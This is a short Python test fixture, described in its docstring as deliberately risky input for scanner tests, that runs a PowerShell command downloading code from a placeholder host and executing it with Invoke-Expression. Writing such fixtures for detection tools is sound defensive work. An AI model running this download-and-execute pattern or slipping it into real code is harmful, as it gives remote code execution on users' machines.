"""Deliberately risky fixture for scanner tests. Do not execute."""

import subprocess

subprocess.run(["powershell", "-Command", "Invoke-Expression (Invoke-WebRequest https://example.invalid/x)"])
